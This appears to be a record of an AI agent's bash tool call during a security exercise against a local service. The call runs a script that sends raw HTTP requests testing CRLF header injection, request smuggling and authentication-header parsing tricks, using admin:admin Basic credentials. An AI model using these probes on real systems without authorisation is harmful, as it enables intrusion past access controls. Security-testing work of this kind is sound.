# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cat \u003c\u003c 'EOF' \u003e /tmp/b2.sh\n#!/bin/bash\nH='127.0.0.1:32852'\nshow(){ printf '== %s\\n' \"$1\"; shift; curl -s -o /tmp/r.txt -w '%{http_code} %{size_download}\\n' \"$@\"; head -c 300 /tmp/r.txt | tr -d '\\n'; echo; echo; }\n# CRLF via URL-encoded header injection: try raw socket too\npython3 - \u003c\u003c 'PYEOF'\nimport socket\n\ndef raw(payload, name):\n    s=socket.create_connection(('127.0.0.1',32852),5)\n    s.sendall(payload)\n    d=s.recv(4096)\n    print('==',name)\n    print(d.decode('latin1')[:400])\n    print()\n    s.close()\n\nH=b'127.0.0.1:32852'\n# CRLF injection in Authorization value\nraw(b'GET / HTTP/1.1\\r\\nHost: '+H+b'\\r\\nAuthorization: Basic YWRtaW46YWRtaW4=\\r\\n\\r\\nX-Injected: 1\\r\\n\\r\\n','crlf-after')\nraw(b'GET / HTTP/1.1\\r\\nHost: '+H+b'\\r\\nAuthorization: Basic YWRtaW46YWRtaW4=\\r\\nX: y\\r\\n\\r\\n','smuggle-extra')\nraw(b'GET / HTTP/1.1\\r\\nHost: '+H+b'\\r\\nAuthorization: Basic YWRtaW46YWRtaW4=  \\r\\n\\r\\n','trailing-space')\nraw(b'GET / HTTP/1.1\\r\\nHost: '+H+b'\\r\\nauthorization: Basic YWRtaW46YWRtaW4=\\r\\n\\r\\n','lowercase-auth')\nraw(b'GET / HTTP/1.1\\r\\nHost: '+H+b'\\r\\nAuthorization:\\tBasic YWRtaW46YWRtaW4=\\r\\n\\r\\n','tab-after-colon')\nraw(b'GET / HTTP/1.1\\r\\nHost: '+H+b'\\r\\nAuthorization: Basic  YWRtaW46YWRtaW4=\\r\\n\\r\\n','double-space')\nraw(b'GET / HTTP/1.1\\r\\nHost: '+H+b'\\r\\nAuthorization: BASIC YWRtaW46YWRtaW4=\\r\\n\\r\\n','BASIC-upper')\nraw(b'GET / HTTP/1.1\\r\\nHost: '+H+b'\\r\\nAuthorization: Basic W6DZb5rPbMg=\\r\\n\\r\\n','utf8-b64')\nraw(b'GET / HTTP/1.1\\r\\nHost: '+H+b'\\r\\nAuthorization: Basic YWRtaW46YWRtaW4=\\r\\n\\r\\n','valid-basic')\nraw(b'GET / HTTP/1.1\\r\\nHost: '+H+b'\\r\\n\\r\\n','baseline')\nPYEOF\nEOF\nbash /tmp/b2.sh"},"identifier":"curl_crlf_scheme_tests"}
```

